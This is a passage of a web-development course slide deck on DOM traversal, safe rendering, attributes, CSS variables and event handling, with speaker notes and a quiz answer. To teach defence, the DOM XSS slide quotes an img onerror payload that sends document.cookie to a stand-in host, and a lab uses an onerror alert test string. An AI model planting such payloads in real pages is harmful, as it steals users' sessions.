  <rect x="8" y="66" width="108" height="34" rx="7" fill="#f8fafc" stroke="#94a3b8" stroke-width="1.5"/>
  <text x="62" y="88" text-anchor="middle" font-size="11" fill="#334155">prevSibling</text>

  <rect x="344" y="66" width="108" height="34" rx="7" fill="#f8fafc" stroke="#94a3b8" stroke-width="1.5"/>
  <text x="398" y="88" text-anchor="middle" font-size="11" fill="#334155">nextSibling</text>

  <rect x="96" y="130" width="116" height="34" rx="7" fill="#eff6ff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="154" y="152" text-anchor="middle" font-size="11.5" fill="#0c4a6e">span.title</text>

  <rect x="248" y="130" width="116" height="34" rx="7" fill="#eff6ff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="306" y="152" text-anchor="middle" font-size="11.5" fill="#0c4a6e">button.del</text>

  <g stroke="#0f766e" stroke-width="1.8" fill="none">
    <path d="M230 64 L230 44"/>
    <path d="M148 83 L118 83 M312 83 L342 83"/>
    <path d="M202 102 L166 128 M258 102 L294 128"/>
  </g>
  <text x="320" y="54" font-size="10.5" font-weight="700" fill="#0f766e">parentElement / closest()</text>
  <text x="230" y="122" text-anchor="middle" font-size="10.5" font-weight="700" fill="#0369a1">children</text>
</svg>
</div>

- Always use **element-only properties** (`children`, `parentElement`, `nextElementSibling`) to skip whitespace `#text` nodes returned by `childNodes` / `nextSibling`!

</div>
<div class="card">

### Static `NodeList` vs Live `HTMLCollection`

| Dimension | `querySelectorAll()` ✅ | `getElementsByClassName()` |
| :--- | :--- | :--- |
| **Collection Type** | **Static `NodeList`** (snapshot) | **Live `HTMLCollection`** |
| **`.forEach()` Support** | ✅ Built-in | ❌ Missing (must convert) |
| **Mid-Loop Mutation** | Stable indices, zero skipped items | Length mutates live; skips items ⚠️ |
| **Selector Power** | Full CSS selector grammar | Single class / tag name only |

```javascript
const list = document.querySelector('#task-list');
const items = list.querySelectorAll('li[data-id]');
// Walk upward to nearest matching ancestor (delegation workhorse)
const card = clickedNode.closest('li[data-id]');
```

</div>
</div>
<div class="callout">
💡 <strong>Decoupled Selector Tip:</strong> Target elements via semantic <code>id</code> or <code>data-*</code> hooks rather than visual CSS classes so styling refactors never break JavaScript behavior.
</div>
</div>

<!--
The parsed DOM tree contains Element, Text, and Comment nodes. Navigating with legacy node-level properties such as childNodes or nextSibling frequently returns unexpected whitespace Text nodes created by HTML indentation; element-specific properties (children, parentElement, firstElementChild, nextElementSibling) skip non-element nodes automatically. Furthermore, querySelectorAll() returns a static NodeList snapshot that supports forEach() and never shifts indices when elements are added or removed mid-loop, eliminating a classic bug class of legacy live HTMLCollections returned by getElementsByClassName() and getElementsByTagName().
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## 4.4 Creating, Batching & Updating: `<template>`, `DocumentFragment` & `replaceChildren()`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Structured Construction: `createElement()` & `<template>`

```html
<!-- Inert HTML template: not rendered, scripts/images do not load -->
<template id="task-row-tpl">
  <li class="task-item">
    <span class="task-title"></span>
    <button type="button" data-action="delete">Delete</button>
  </li>
</template>
```

```javascript
const tpl = document.querySelector('#task-row-tpl');
function buildTaskNode(task) {
  const frag = tpl.content.cloneNode(true); // Deep-clone inert template
  const li = frag.querySelector('li');
  li.dataset.id = task.id;
  frag.querySelector('.task-title').textContent = task.title;
  return frag;
}
```

</div>
<div class="card">

### Off-Screen Batching & Atomic `replaceChildren()`

```javascript
function renderTasks(listEl, tasks) {
  // Assemble off-screen in a DocumentFragment to avoid per-item reflows
  const batch = document.createDocumentFragment();
  for (const task of tasks) {
    batch.append(buildTaskNode(task));
  }
  // Single atomic clear + insert with zero HTML parser overhead!
  listEl.replaceChildren(batch);
}

// Clear a container cleanly (replaces listEl.innerHTML = '')
listEl.replaceChildren();
```

- **Prevent Layout Thrashing**: Interleaving layout reads (`offsetHeight`) and DOM writes inside loops forces synchronous reflows; build off-screen and commit once.

</div>
</div>
<div class="callout">
✅ <strong>Modern ChildNode APIs:</strong> Prefer <code>append()</code>, <code>prepend()</code>, <code>before()</code>, <code>after()</code>, <code>remove()</code>, and <code>replaceChildren()</code> over verbose legacy <code>parentNode.removeChild()</code>.
</div>
</div>

<!--
Efficient list rendering balances markup clarity with browser layout performance. The HTML5 <template> element parses markup into an inert DocumentFragment that stays out of the active document—avoiding eager image fetches or layout work—until cloned via tpl.content.cloneNode(true) and populated safely via textContent. Grouping newly created elements inside a DocumentFragment and committing them with Element.prototype.replaceChildren(batch) performs clearing and insertion in a single atomic operation, avoiding HTML parser overhead, satisfying strict Trusted Types security policies, and coalescing DOM changes into one MutationObserver notification.
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## 4.4 Security First: `textContent` vs `innerHTML` & DOM XSS Surface

<div class="card-deck">
<div class="two-columns">
<div class="card">

### ❌ Dangerous DOM Sink: Untrusted `innerHTML`

```javascript
// If task.title comes from user input, URL params, or an external API:
// '<img src=x onerror=fetch("https://evil.site/?c="+document.cookie)>'
listEl.innerHTML += `<li>${task.title}</li>`;
```

- **Three Severe Consequences**:
  1. **DOM XSS Execution**: Injected scripts run with full same-origin privileges, exfiltrating `localStorage` data, non-`HttpOnly` cookies, or active sessions.
  2. **Breaks Strict CSP & Trusted Types**: Modern enterprise security policies block raw string assignments to `innerHTML`.
  3. **Destroys State & Listeners**: `+=` re-serializes and destroys every existing child node and attached event listener on every call!

</div>
<div class="card">

### ✅ Safe Alternatives & Security Boundaries

| Requirement | Secure Modern Approach |
| :--- | :--- |
| **Display any text value** | Always `el.textContent = str` (inert `#text` node) |
| **Empty a container** | `el.replaceChildren()` (never `innerHTML = ''`) |
| **Assign link URLs** | Validate `new URL(u).protocol` is `https:` / `http:` (block `javascript:`!) |
| **Render rich user HTML** | Sanitize first via strict allowlist (DOMPurify / Sanitizer API) |

```javascript
// Safe text assignment + explicit URL protocol allowlist
link.textContent = item.label;
const parsed = new URL(item.href, window.location.origin);
if (parsed.protocol === 'https:' || parsed.protocol === 'http:') {
  link.href = parsed.href;
}
```

</div>
</div>
<div class="callout">
🛡️ <strong>Zero-Trust Rule:</strong> Treat every string from form inputs, <code>URLSearchParams</code>, <code>localStorage</code>, and remote APIs as potentially hostile—default unconditionally to <code>textContent</code>.
</div>
</div>

<!--
DOM-based Cross-Site Scripting (DOM XSS) remains one of the highest-impact client-side vulnerabilities in the OWASP Top 10. It occurs whenever untrusted sources (user input, query strings, external JSON) reach HTML-parsing or code-executing sinks such as innerHTML, outerHTML, insertAdjacentHTML, document.write, or unvalidated href attributes carrying javascript: URLs. Building DOM structures with document.createElement() and populating strings exclusively via textContent eliminates DOM XSS structurally because the browser never invokes the HTML parser. When rich markup is genuinely required, run it through an audited allowlist sanitizer and enforce Content-Security-Policy (CSP) and Trusted Types headers for defense in depth.
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## Interactive Lab: DOM XSS Defense (innerHTML vs. textContent)

<div class="web-lab-stage" id="ch04-xss-lab">
<div class="web-lab-toolbar">
<button type="button" class="web-lab-btn" data-payload="Alice">Safe Input: Alice</button>
<button type="button" class="web-lab-btn" data-payload="&lt;b&gt;Hello&lt;/b&gt;">HTML Tag: &lt;b&gt;Hello&lt;/b&gt;</button>
<button type="button" class="web-lab-btn is-active" data-payload="&lt;img src=x onerror=alert('XSS')&gt;">XSS Attack: &lt;img src=x onerror=alert('XSS')&gt;</button>
</div>
<div style="display:flex;align-items:center;gap:10px;">
<span style="font-size:14px;font-weight:700;color:#134e4a;white-space:nowrap;">Simulated User Input:</span>
<input type="text" class="web-lab-input" data-xss-input value="&lt;img src=x onerror=alert('XSS')&gt;" aria-label="Simulated user input string" />
</div>
<div class="web-lab-grid">
<div class="web-lab-panel" style="border-top-color:#dc2626;">
<h3>⚠️ Unsafe: <code>el.innerHTML = userInput</code></h3>
<div><span class="web-lab-badge is-danger" data-xss-unsafe-badge>🚨 XSS Executed! Cookie/Session at risk</span></div>
<div data-xss-unsafe-preview style="background:#fff5f5;border:1.5px solid #fca5a5;border-radius:8px;padding:10px 12px;min-height:54px;font-size:14px;">
<span style="display:inline-block;padding:2px 7px;background:#fee2e2;color:#991b1b;border-radius:5px;font-weight:700;margin-right:6px;">🖼️ [Broken img]</span>
<span style="color:#b91c1c;font-weight:700;">⚡ Malicious handler triggered! Page origin compromised.</span>
</div>
<div class="web-lab-console" data-xss-unsafe-tree style="min-height:76px;">&lt;li&gt;
  └─ &lt;img src=x onerror=alert('XSS')&gt;  ← ⚠️ Script/Handler Executed!</div>
</div>
<div class="web-lab-panel">
<h3>✅ Safe: <code>el.textContent = userInput</code></h3>
<div><span class="web-lab-badge" data-xss-safe-badge>✅ Safe TextNode Only</span></div>
<div data-xss-safe-preview style="background:#f0fdfa;border:1.5px solid #99f6e4;border-radius:8px;padding:10px 12px;min-height:54px;font-family:'Fira Code',monospace;font-size:13.5px;color:#0f172a;word-break:break-all;">&lt;img src=x onerror=alert('XSS')&gt;</div>
<div class="web-lab-console" data-xss-safe-tree style="min-height:76px;">&lt;li&gt;
  └─ #text "&lt;img src=x onerror=alert('XSS')&gt;"  ← ✅ Literal TextNode only</div>
</div>
</div>
<div class="callout" style="font-size:15px;padding:9px 14px;">
🛡️ <strong>Defense Principle:</strong> <code>innerHTML</code> invokes the browser HTML parser and instantiates executable element nodes; <code>textContent</code> and <code>replaceChildren()</code> always create inert <code>#text</code> nodes, neutralizing DOM XSS at the source.
</div>
</div>

<!--
This interactive sandbox contrasts the DOM parse tree produced by an unsafe HTML sink (innerHTML) against the safe text API (textContent) across three representative inputs: benign plain text, formatting markup, and an event-handler XSS payload. In real browsers, passing untrusted input containing onerror, onload, or javascript: payloads into innerHTML invokes the HTML parser and executes injected JavaScript under the page's same-origin privileges, exposing non-HttpOnly cookies, localStorage tokens, and authenticated API sessions. Assigning the identical payload to textContent bypasses the HTML parser completely and constructs a single literal Text node, rendering angle brackets and quotes harmlessly. For instructional safety, the left panel performs static pattern analysis in JavaScript to simulate HTML parser hazards without ever executing real untrusted scripts inside the slide deck.
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## 4.4 Attributes, Properties, `dataset` & `classList`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### HTML Attribute vs DOM Property Synchronization

| Aspect | HTML Attribute (`getAttribute`) | DOM Property (`el.prop`) |
| :--- | :--- | :--- |
| **Value Type** | Always **string** or `null` | Typed (`boolean`, `number`, object) |
| **Form `value`** | Reflects **initial default** only ⚠️ | Reflects **live user input** ✅ |
| **Boolean Attrs** | Presence = true (`disabled=""`) | `btn.disabled = true / false` ✅ |

```javascript
// <input id="q" value="init" type="checkbox" checked>
input.value;                  // Current live text typed by user
input.getAttribute('value');  // Still returns initial 'init'!
checkbox.checked = false;     // Never use setAttribute('checked', 'false')!
```

</div>
<div class="card">

### `dataset` Data Hooks & `classList` State Control

```javascript
// HTML: <li class="task-item" data-task-id="t-101" data-status="todo">
// Hyphenated data-task-id maps automatically to dataset.taskId
const id = itemEl.dataset.taskId;        // 't-101'
itemEl.dataset.status = 'done';          // Syncs back to HTML attribute

// Clean visual state toggling (never concatenate className strings)
banner.classList.add('is-visible', 'is-ready');
banner.classList.remove('is-loading');
banner.classList.toggle('is-warn', hasError); // Second arg forces state!
banner.classList.replace('is-todo', 'is-done');
```

- **Clean Separation**: Keep behavioral IDs and state in `data-*` attributes while CSS classes focus strictly on styling.

</div>
</div>
<div class="callout">
⚠️ <strong>Classic Boolean Trap:</strong> Calling <code>btn.setAttribute('disabled', 'false')</code> actually <strong>disables</strong> the button because any non-null attribute presence means true! Always set <code>btn.disabled = false</code>.
</div>
</div>

<!--
Distinguishing HTML attributes (serialized markup key-value pairs) from DOM properties (typed fields on in-memory JavaScript element objects) prevents recurring form and state bugs. While standard attributes such as id sync bidirectionally, input value and checkbox checked attributes initialize defaultValue and defaultChecked only—subsequent user edits update DOM properties exclusively. Custom data-* attributes expose a bidirectional camelCase interface via element.dataset, and classList.toggle(className, force) replaces verbose conditional add/remove branching cleanly.
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## 4.4 Clean JS ⇄ CSS Communication: Custom Properties, `<dialog>` & `inert`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Passing Dynamic State via CSS Variables (Avoid Inline Styling)

```javascript
// ✅ JS computes state and writes a semantic CSS Custom Property
const rate = Math.round((done / total) * 100);
progressBar.style.setProperty('--progress', `${rate}%`);
```

```css
/* Gradients, responsive widths & transitions remain purely in CSS */
.progress-fill {
  width: var(--progress, 0%);
  background: linear-gradient(90deg, #0d9488, #14b8a6);
  transition: width 0.25s ease;
}
```

- **Why Better?**: Eliminates scattered `el.style.color` / `el.style.padding` rules in JS and keeps dark mode and media queries cleanly inside CSS.

</div>
<div class="card">

### Driving Native `<dialog>` Overlays & `inert`

```html
<!-- Native modal provides semantics automatically; omit role/aria-modal -->
<dialog id="task-dialog" closedby="any"
  aria-labelledby="dialog-title">
  <form method="dialog">...</form>
</dialog>
```

```javascript
dialog.showModal(); // Top Layer, inert background, Esc & focus return
dialog.addEventListener('close', () => {
  const action = dialog.returnValue;
  dialog.returnValue = ''; // Reset to avoid reading stale value next time
});

// Disable clicks, Tab focus & screen readers on background during drawers
mainContent.inert = drawerIsOpen;
```

</div>
</div>
<div class="callout">
💡 <strong>Accessibility & Scroll Polish:</strong> Pair <code>dialog:modal</code> and <code>dialog::backdrop</code> with <code>overscroll-behavior: contain</code> to prevent background scroll chaining; <code>inert</code> blocks pointer, keyboard, and assistive tech interaction in one line.
</div>
</div>

<!--
Modern web architecture narrows the JS-to-CSS boundary: discrete UI states toggle classes or data-state attributes, while continuous values (progress percentages, pointer coordinates, scroll ratios) flow into CSS Custom Properties via style.setProperty(). For modal workflows, native <dialog> opened via showModal() provides browser-managed Top Layer promotion (eliminating z-index conflicts), automatic background inertness, focus trapping, Escape dismissal, and focus restoration upon close. For non-modal drawers or busy panels, the standard HTML inert property replaces fragile manual tabindex and aria-hidden bookkeeping.
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## Interactive Lab: <code>dataset</code>, <code>classList</code> &amp; CSS Variable Live Sync

<div class="web-lab-stage" id="ch04-dom-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" data-dom-status="todo">data-status="todo"</button>
  <button type="button" class="web-lab-btn" data-dom-status="active">data-status="active"</button>
  <button type="button" class="web-lab-btn" data-dom-status="done">data-status="done"</button>
  <span style="font-size:13px;font-weight:700;color:#134e4a;margin-left:8px;">Progress (--progress):</span>
  <input id="dom-sl-rate" type="range" min="0" max="100" step="5" value="65" style="width:150px;accent-color:#0d9488;cursor:pointer;">
  <span class="web-lab-badge" id="dom-val-rate">65%</span>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
  <h3>🖥️ Live Rendered UI (Driven by <code>data-*</code> &amp; <code>--progress</code>)</h3>
  <div id="dom-live-card" data-status="todo" style="border:2px solid #94a3b8;border-radius:10px;padding:12px 14px;background:#ffffff;transition:all 0.2s ease;">
    <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px;">
      <strong id="dom-live-title" style="color:#0f172a;font-size:15px;">Study Sprint · Lab 04 Task Card</strong>
      <span id="dom-live-pill" class="web-lab-badge">todo 📝 Pending</span>
    </div>
    <div style="background:#e2e8f0;height:14px;border-radius:999px;overflow:hidden;">
      <div id="dom-live-fill" style="width:65%;height:100%;background:linear-gradient(90deg,#0d9488,#14b8a6);transition:width 0.2s ease;"></div>
    </div>
    <div style="font-size:12px;color:#64748b;margin-top:6px;" id="dom-live-caption">Width driven by style.setProperty('--progress', '65%')</div>
  </div>
</div>
<div class="web-lab-panel">
  <h3>⚙️ JS Mutates Semantic State Only (No Visual Hardcoding)</h3>
  <div class="web-lab-console" id="dom-lab-console" style="min-height:112px;"></div>
  <div class="callout" style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
    💡 <strong>Clean Boundary:</strong> JS updates <code>dataset.status</code>, <code>classList</code>, and <code>--progress</code>; CSS owns border colors, badges, and smooth transitions.
  </div>
</div>
</div>
</div>

<!--
This live preview simulator demonstrates the clean separation of concerns between JavaScript and CSS. Rather than imperatively mutating card.style.borderColor or backgroundColor inside JS, scripts update only semantic data-* attributes, classList toggles, and the --progress Custom Property; CSS attribute selectors and var(--progress) handle every visual rendering detail cleanly.
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## Concept Check Question (CCQ 4)

<div class="ccq-columns">
<div class="ccq-text">

A developer must clear `<ul id="list">` and safely render untrusted user comments from an external API (`comments`). Which implementation **simultaneously prevents DOM XSS, batches updates efficiently, and avoids live-collection skipping bugs**?

- **A.** Remove old nodes by looping over `getElementsByTagName('li')`, then append each comment via `list.innerHTML +=` template literals.
- **B.** Clear the list using `list.innerHTML = ''`, then inject all comment markup in one batch via `insertAdjacentHTML('beforeend', ...)`.
- **C.** Build nodes with `createElement('li')` and `li.textContent = msg`, then commit them atomically via `list.replaceChildren(...nodes)`.
- **D.** Query static nodes via `querySelectorAll('li')`, then assign each comment string directly to each element's `outerHTML` property.

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🛡️</div>
<strong>CCQ 4</strong><br>
<code>textContent</code> Defense<br>
<code>replaceChildren()</code><br>
Static vs Live Lists
</div>
</div>
</div>

<!--
This concept check evaluates the three pillars of safe and performant DOM rendering from Section 4.4. Option A iterates a live HTMLCollection (getElementsByTagName), risking skipped elements during removal, while innerHTML += causes DOM XSS and quadratic re-parsing overhead. Option B relies on insertAdjacentHTML, which invokes the HTML parser and remains vulnerable to DOM XSS on untrusted comments. Option D similarly exposes DOM XSS via outerHTML and cannot adjust list length dynamically. Only Option C constructs inert Text nodes via textContent and performs atomic clearing and batched insertion via replaceChildren(...nodes). Correct answer: C.
-->

---
<!-- _class: lead -->
<!-- header: '4.5 Events, Forms & Performance' -->

# 4.5 Events, Forms & Performance
### `addEventListener`, 3-Phase Propagation, Delegation & Rate Limiting

> Combine standard event lifecycles, `O(1)` delegation, and debounce/throttle controls to build smooth, leak-free UIs.

<!--
Section 4.5 (Slides 34 through 41) covers browser event-driven architecture in depth: addEventListener options and clean AbortController teardown, the three-phase propagation lifecycle (Capturing, Target, Bubbling), O(1) parent event delegation reinforced by an interactive simulator, FormData and accessible keyboard/toast handling, decoupled CustomEvent messaging, and debounce versus throttle rate limiting for high-frequency events, ending with CCQ 5.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## 4.5 `addEventListener()` Architecture, Options & `AbortController`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Why Inline `onclick="..."` Is Banned

- ❌ **Violates Strict CSP**: Inline event handlers fail Content Security Policy `unsafe-inline` restrictions.
- ❌ **Single-Handler Overwrite**: DOM Level 0 `el.onclick = fn` overwrites any previously registered callback.
- ✅ **`addEventListener(type, fn, options)` Options**:

| Option | Behavior & Engineering Benefit |
| :--- | :--- |
| `{ once: true }` | Auto-removes listener after first firing (e.g., `transitionend`) |
| `{ passive: true }` | Promises no `preventDefault()`, enabling smooth scrolling |
| `{ capture: true }` | Intercepts event during top-down Capturing phase |
| `{ signal }` | Links to an `AbortSignal` for one-call batch teardown ✅ |

</div>
<div class="card">

### Clean Batch Teardown with `AbortController`

```javascript
// Create one controller per component—no need to retain callback refs!
const controller = new AbortController();
const { signal } = controller;

window.addEventListener('resize', onResize, { signal });
window.addEventListener('keydown', onKeyDown, { signal });
scrollBox.addEventListener('scroll', onScroll, {
  passive: true,
  signal,
});

// On panel unmount or modal close: detach ALL listeners in one line!
function destroyPanel() {
  controller.abort();
}
```

</div>
</div>
<div class="callout">
💡 <strong>Eliminating <code>removeEventListener</code> Leaks:</strong> Anonymous arrow functions or <code>fn.bind(this)</code> cannot be removed cleanly via <code>removeEventListener()</code>; passing <code>{ signal }</code> guarantees 100% deterministic cleanup.
</div>
</div>

<!--
Forgotten event listeners attached to long-lived objects such as window or document are a primary source of memory leaks in interactive web applications. Traditional removeEventListener() requires retaining exact references to each callback function and matching capture flags, failing silently whenever inline arrow functions or bound wrappers are used. Passing an AbortController's signal option into addEventListener() ties an entire group of listeners to a single lifecycle handle—calling controller.abort() detaches them all atomically. Meanwhile, setting passive: true on wheel, touch, and scroll handlers permits the compositor thread to scroll immediately without blocking on JavaScript execution.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## 4.5 Three-Phase Event Propagation: Capturing ➔ Target ➔ Bubbling

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### W3C UI Events Propagation Path

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 186" width="100%" role="img" aria-label="Three-phase DOM event propagation diagram showing Capturing down from window to button, Target at button, and Bubbling back up to window" style="max-height:190px;display:block;">
  <rect x="135" y="8" width="190" height="30" rx="6" fill="#f8fafc" stroke="#64748b" stroke-width="1.6"/>
  <text x="230" y="28" text-anchor="middle" font-size="12" font-weight="700" fill="#1e293b">window ➔ document</text>

  <rect x="148" y="54" width="164" height="30" rx="6" fill="#f0fdfa" stroke="#0d9488" stroke-width="1.6"/>
  <text x="230" y="74" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">ul#task-list (ancestor)</text>

  <rect x="160" y="100" width="140" height="30" rx="6" fill="#eff6ff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="230" y="120" text-anchor="middle" font-size="12" font-weight="700" fill="#0c4a6e">li.task-item</text>

  <rect x="150" y="146" width="160" height="32" rx="6" fill="#ccfbf1" stroke="#0f766e" stroke-width="2.2"/>
  <text x="230" y="167" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">2. Target: button.del</text>

  <path d="M98 22 L98 158" stroke="#d97706" stroke-width="3" fill="none"/>
  <polygon points="98,166 92,154 104,154" fill="#d97706"/>
  <text x="52" y="82" text-anchor="middle" font-size="11.5" font-weight="700" fill="#b45309">1. Capturing</text>
  <text x="52" y="98" text-anchor="middle" font-size="10.5" fill="#92400e">Top-Down</text>
  <text x="52" y="114" text-anchor="middle" font-size="10" fill="#92400e">(capture: true)</text>

  <path d="M362 162 L362 26" stroke="#2563eb" stroke-width="3" fill="none"/>
  <polygon points="362,18 356,30 368,30" fill="#2563eb"/>
  <text x="410" y="82" text-anchor="middle" font-size="11.5" font-weight="700" fill="#1d4ed8">3. Bubbling</text>
  <text x="410" y="98" text-anchor="middle" font-size="10.5" fill="#1e40af">Bottom-Up</text>
  <text x="410" y="114" text-anchor="middle" font-size="10" fill="#1e40af">(Default Phase)</text>
</svg>
</div>

</div>
<div class="card">

### Critical Properties & Flow Control

- **`event.target` vs `event.currentTarget`**:
  - `event.target`: The deepest originating node actually clicked (e.g., an inner `<svg>` icon).
  - `event.currentTarget`: The element whose listener is currently executing (e.g., parent `<ul>`).
- **`preventDefault()` vs `stopPropagation()`**:
  - `preventDefault()`: Cancels browser default behavior (form reload, link navigation) **without** halting bubbling.
  - `stopPropagation()`: Halts propagation to subsequent nodes (use sparingly—breaks ancestor delegation and light-dismiss!).
- **Non-Bubbling Events**: `focus` / `blur` (use bubbling `focusin` / `focusout` instead), `scroll`, `mouseenter`.

</div>
</div>
<div class="callout">
⚠️ <strong>Handle <code>stopPropagation()</code> with Care:</strong> Stopping bubbling inside nested controls silently breaks parent delegation, outside-click menu dismissal, and telemetry trackers.
</div>
</div>

<!--
Under the W3C UI Events specification, dispatched DOM events traverse three phases: Capturing descends from window to the target's parent (invoking listeners registered with capture: true), Target fires at the originating element, and Bubbling ascends back to window (the default addEventListener phase). Engineers must carefully distinguish event.target (the fixed originating node) from event.currentTarget (the element hosting the currently running listener) and note that focus and blur do not bubble—delegated focus management should subscribe to focusin and focusout instead.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## 4.5 Event Delegation (`O(1)` Pattern) for Dynamic Lists

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Why Avoid Per-Item Button Listeners?

- **Memory & Setup Overhead**: 500 task rows × 4 action buttons = **2,000 separate listeners** (`O(N)`).
- **Dynamic Node Drift**: Newly inserted or `replaceChildren()`-rendered `<li>` items silently ignore clicks unless rebound manually.
- **Event Delegation Advantage**: Rely on bubbling to attach **1 single listener** on the stable parent container (`<ul id="task-list">`) — `O(1)` memory and setup cost.

</div>
<div class="card">

### Production-Safe Event Delegation Pattern

```javascript
// One O(1) parent listener handles all current & future list buttons
taskList.addEventListener('click', (event) => {
  // 1. Matches even when clicking an inner <span> or <svg> icon!
  const btn = event.target.closest('button[data-action]');
  if (!btn || !taskList.contains(btn)) return;

  // 2. Locate enclosing task row & extract its semantic data ID
  const itemEl = btn.closest('li[data-id]');
  if (!itemEl) return;

  const { id } = itemEl.dataset;
  const { action } = btn.dataset;
  dispatchTaskAction(id, action);
});
```

</div>
</div>
<div class="callout">
🎯 <strong>Implementation Key:</strong> Always match via <code>event.target.closest('button[data-action]')</code> rather than <code>event.target.tagName === 'BUTTON'</code> so clicks on nested icons or text spans work reliably!
</div>
</div>

<!--
Event Delegation leverages event bubbling to manage interactions across large or dynamically re-rendered collections with a single O(1) listener attached to a stable ancestor element. This eliminates per-row listener allocation overhead, prevents detached-node leaks across replaceChildren() renders, and works automatically for elements added later. Two defensive guards make delegation bulletproof: calling event.target.closest(selector) handles clicks on nested icons or badges inside a button, while verifying taskList.contains(btn) ensures nested delegate containers never misattribute clicks to an outer ancestor's button.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## Interactive Lab: Event Propagation & Delegation Simulator

<div class="web-lab-stage" id="ch04-event-lab">
<div class="web-lab-toolbar">
<button type="button" class="web-lab-btn is-active" data-ev-toggle="capture">✅ Enable Capture Listeners (capture: true)</button>
<button type="button" class="web-lab-btn" data-ev-toggle="stop">⬜ Call stopPropagation() at Target</button>
<button type="button" class="web-lab-btn" data-ev-reset>↺ Reset Log</button>
<span class="web-lab-badge is-warn">1. Capture</span>
<span class="web-lab-badge">2. Target</span>
<span class="web-lab-badge" style="background:#dbeafe;color:#1e40af;">3. Bubble</span>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
<h3>Nested DOM Hierarchy (Click Any Layer to Trace)</h3>
<div class="ev-ring" data-ev-node="grandparent" style="cursor:pointer;">
<div style="font-family:'Fira Code',monospace;font-size:13px;font-weight:700;color:#134e4a;margin-bottom:8px;">div#grandparent <span class="web-lab-badge" style="font-size:11px;">Delegated Listener</span></div>
<div class="ev-ring" data-ev-node="parent" style="cursor:pointer;">
<div style="font-family:'Fira Code',monospace;font-size:13px;font-weight:700;color:#334155;margin-bottom:8px;">section#parent</div>
<div class="ev-ring" data-ev-node="button" style="text-align:center;padding:12px;">
<button type="button" class="web-lab-btn is-active" data-ev-trigger="button" style="font-size:14.5px;padding:8px 16px;">🎯 Click Me (#child-btn)</button>
</div>
</div>
</div>
<div style="font-size:13px;color:#475569;">💡 Tip: Click the button to watch all 3 phases, then enable <code>stopPropagation()</code> to see why ancestor delegation breaks!</div>
</div>
<div class="web-lab-panel">
<h3>Live Propagation Order &amp; Delegation Log</h3>
<div class="web-lab-console" data-ev-log style="min-height:178px;max-height:200px;overflow-y:auto;">1. [Capture] div#grandparent
2. [Capture] section#parent
3. [Target]  button#child-btn
4. [Bubble]  section#parent
5. [Bubble]  div#grandparent — closest('button') matched! ✅</div>
<div class="callout" data-ev-summary style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
Click any nested box on the left to animate Capturing descent, Target invocation, and Bubbling ascent step by step (320ms intervals).
</div>
</div>
</div>
</div>

<!--
This simulator visualizes the three-phase DOM event dispatch lifecycle defined in the W3C UI Events specification. Clicking the innermost button#child-btn first dispatches downward from div#grandparent through section#parent (Capturing phase, firing only listeners registered with capture: true), reaches the originating element (Target phase), and then ascends back through ancestors (Bubbling phase, the default addEventListener behavior). Event delegation relies on that final bubbling step reaching div#grandparent so event.target.closest('button') can match the clicked control. Toggling stopPropagation() at the Target halts upward traversal immediately, demonstrating concretely why indiscriminate use of stopPropagation() silently breaks ancestor event delegation, dropdown light-dismissal, and analytics instrumentation.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## 4.5 Form & Keyboard Events: `FormData`, `e.key` & Accessible UI Patterns

<div class="card-deck">
<div class="two-columns">
<div class="card">

### `submit` + `new FormData(form)` & `input` vs `change`

```javascript
taskForm.addEventListener('submit', (event) => {
  event.preventDefault(); // Stop default full-page reload
  // Extract every named control (text, checkboxes, files) at once
  const fd = new FormData(event.currentTarget);
  const title = String(fd.get('title') ?? '').trim();
  const tags = fd.getAll('tag');
  if (!title) return;
  addTask({ title, tags });
  event.currentTarget.reset();
});
```

- **`input` event**: Fires **immediately** on every keystroke or paste (ideal for live search and character counters).
- **`change` event**: Fires on **commit / blur** (or `<select>` / checkbox toggle).

</div>
<div class="card">

### Keyboard `e.key`, Tabs & Accessible Toast (`aria-live`)

```javascript
// 1. Always use readable event.key (never deprecated event.keyCode!)
tabList.addEventListener('keydown', (e) => {
  if (e.key === 'ArrowRight' || e.key === 'ArrowDown') {
    focusNextTab();
  } else if (e.key === 'Escape') {
    closeActiveOverlay();
  }
});

// 2. Live-region Toast: keep container mounted in HTML upfront
// <div id="toast" role="status" aria-live="polite"></div>
function showToast(msg) {
  toastEl.textContent = msg; // Screen readers announce politely
}
```

- Check `event.isComposing` on `keydown` so pressing Enter during CJK IME composition never submits forms prematurely!

</div>
</div>
<div class="callout">
♿ <strong>Keyboard &amp; Screen-Reader Rule:</strong> Every interactive pattern (tabs, dropdowns, modals) must support <code>Enter</code> / <code>Space</code> / <code>Escape</code> / arrow keys and announce async updates via <code>aria-live="polite"</code>.
</div>
</div>

<!--
